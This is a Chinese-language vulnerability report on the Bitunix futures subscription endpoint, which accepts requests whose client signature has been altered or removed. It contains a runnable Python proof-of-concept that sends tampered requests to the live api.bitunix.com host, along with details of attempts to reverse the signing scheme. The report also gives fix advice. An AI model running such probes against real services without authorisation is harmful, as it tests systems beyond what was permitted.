# Bitunix /futures/subscribeV2 缺失签名/完整性校验（客户端加签形同虚设）

## 一句话结论
`POST https://api.bitunix.com/futures/subscribeV2` 服务端**不消费** body 里的 `sign`（32hex MD5），
**也不消费** `bu-guard-token` / `bu-guard-info` 头。sign 改 1 位、置全 0、整体删除、time+1、
channels 反序/增删/清空、以及完全不带任何 guard 头 —— 全部仍返回 `HTTP 200 + code0 + 约 22.8KB 真实行情`。

**影响边界（必读）**：该端点返回的是**公开行情快照**，直接数据价值低。真实危害只是证明
「客户端 BUAGuard 加签」在**这类端点上**不构成服务端信任门。它与 `/spot/api/app/*` 上真正执行
`code10046 Signature failed` 的签名门是**两种语义**，不能据此认定任何私有端点可免签。

## 前置条件
- HTTPS 可达 `api.bitunix.com`（Cloudflare 前置）。
- 零账号 / 零 Token / 零 Cookie / 零 guard 头。
- 一份**合法基线 body**：从官方 App/H5 直接抓包即可（无需逆向算法）。
- 本机有 TUN / fake-IP / 全局代理时必须 `trust_env=False` 或 `curl --noproxy '*'`，
  否则可能拿到代理拦截页，把 200 误判成命中。

## 基线 body（抓包样本，2655B，channels=100）
```json
{
  "channels": ["futures_ticker_btcusdt", "... 任意 1~100 个合法 channel"],
  "sign": "b68bf590967f35b82570fb88437e8ec8",
  "time": 1794310214
}
```
请求：`Content-Type: application/json`，不带 `bu-guard-token` / `bu-guard-info`。

基线响应：`HTTP 200 / 22815B / {"code":0,"data":{"futures_ticker_1000bonkusdt":{"ts":"2026-11-10T19:43:19+08:00","close":"0.002796","high":"0.002891","low":"0.002722","amount":"506995.48189",...}}}`

## 对照矩阵（18 发实测）
| 编号 | 变更 | 响应 | 判定 |
|---|---|---|---|
| A2 | 基线，无 guard 头 | 200 / 22815B / code0 真实行情 | 基线 |
| A3 | sign 首字符改 1 位（b→c） | 200 / 22820B / code0 | 不校验 |
| A8 | sign = "0"*32 | 200 / 22779B / code0 | 不校验 |
| A9 | 删除 sign 字段 | 200 / 22795B / code0 | **不消费签名**（强判据） |
| A4 | time + 1 | 200 / code0 | 无时间窗/防重放 |
| A5 | channels 反序 | 200 / code0 | 无整串校验 |
| A6 | channels 删 1 元素 | 200 / code0 | 无整串校验 |
| A7 | channels 加伪元素 | 200 / code0 | 无整串校验 |
| A10 | channels = [] | 200 / 26B `{"code":0,"msg":"Success"}` | 无参数层完整性 |
| B5 | bu-guard-token 换随机 210B base64 | 200 / 22824B / code0 | 不消费 guard 头 |

全程**零一例** `code10046 Signature failed`。

## 复现脚本
```python
#!/usr/bin/env python3
"""Bitunix /futures/subscribeV2 签名/完整性校验缺失 —— 四态对照 PoC.
用法: python bitunix_subscribeV2_sign_bypass.py body.json
body.json 为 App 抓包得到的一发合法订阅体(含 channels/sign/time)。
"""
import json, sys, time, copy
import requests

URL = "https://api.bitunix.com/futures/subscribeV2"
HDRS = {"Content-Type": "application/json", "User-Agent": "ARTEX_UA"}
S = requests.Session()
S.trust_env = False          # 本机有 TUN/全局代理时必须

def send(name, body, headers=None):
    h = dict(HDRS)
    if headers:
        h.update(headers)
    try:
        r = S.post(URL, data=json.dumps(body, separators=(",", ":")),
                   headers=h, timeout=20, verify=False)
    except Exception as e:
        print(f"[{name}] EXC {e}")
        return None
    code = None
    try:
        code = r.json().get("code")
    except Exception:
        pass
    print(f"[{name}] {r.status_code} / {len(r.content)}B / code={code}")
    return r

def main(path):
    base = json.load(open(path, encoding="utf-8"))

    # 0) 基线
    send("A2-baseline", base)

    # 1) sign 改 1 位
    b = copy.deepcopy(base)
    if b.get("sign"):
        b["sign"] = ("c" if b["sign"][0] != "c" else "d") + b["sign"][1:]
    send("A3-sign-1bit", b)

    # 2) sign 全 0
    b = copy.deepcopy(base); b["sign"] = "0" * 32
    send("A8-sign-zero", b)

    # 3) 删除 sign + 不带任何 guard 头（强判据）
    b = copy.deepcopy(base); b.pop("sign", None)
    send("A9-no-sign-no-guard", b)

    # 4) time 平移
    b = copy.deepcopy(base); b["time"] = int(b.get("time", 0)) + 1
    send("A4-time+1", b)

    # 5) channels 变形
    b = copy.deepcopy(base); b["channels"] = list(reversed(b.get("channels", [])))
    send("A5-channels-reversed", b)

    b = copy.deepcopy(base); b["channels"] = b.get("channels", [])[:-1]
    send("A6-channels-pop", b)

    b = copy.deepcopy(base); b["channels"] = b.get("channels", []) + ["futures_ticker_fakeusdt"]
    send("A7-channels-fake", b)

    # 6) 清空 channels
    b = copy.deepcopy(base); b["channels"] = []
    send("A10-channels-empty", b)

    # 7) 伪造 guard 头
    send("B5-random-guard", base, {"bu-guard-token": "A" * 280})

if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "body.json")
```

## 判据
- **不校验**：`200` + `size≈22.8KB` + `{"code":0,"data":{<ticker>:{"close":"...","high":"..."}}}`，尤其 **A9（删 sign 且无 guard 头）仍 code0**。
- **校验生效**：`code10046` / `Signature failed`（同网关在 `/spot/api/app/*` 上确实会回这个码，可用作正控）。
- 仅改 1 位字符通过只能说明「弱校验/只校验非空」，**必须**做删字段那一发才能下「不消费签名」的结论。

## 失败时的常见原因
1. **代理拦截页**：本机 TUN/fake-IP 把请求劫到本地代理，返回的不是交易所响应 → `trust_env=False` / `curl --noproxy '*'`。
2. **body 不合法**：channels 用了不存在的频道名或超过 100 个，可能回空 data 或参数错误，被误判为「有门」。
3. **Cloudflare 挑战**：出口 IP 被挑战时回 HTML 而非 JSON，先看 `Content-Type` 与 body 首字节。
4. **拿错端点**：`/futures/subscribeV2` 与 `/spot/api/app/*` 不是同一套门；后者的 code10046 不能反推前者。

## 离线签名复算结论（省得重复劳动）
8 条真实样本 × 约 220 万种候选构造（channels/time 各种序列化 + SALT=
`buaguard_default_salt_v1` / RID / DID / PV / TOKEN_VERSION + 16 种分隔符 + 双次 md5）**零命中**。
即：不存在可复用的通用加签公式；而本条目已证明该端点根本不需要 sign，无需再逆算法。

## 修复建议（给防守方）
- 若该端点设计为公开行情，直接移除客户端加签（避免虚假安全感）。
- 若确需防刷，在网关层做限流/频道白名单，而不是只在客户端算 MD5。
- 不要把「客户端加签」当成私有端点的鉴权；鉴权必须在服务端按资源做归属校验。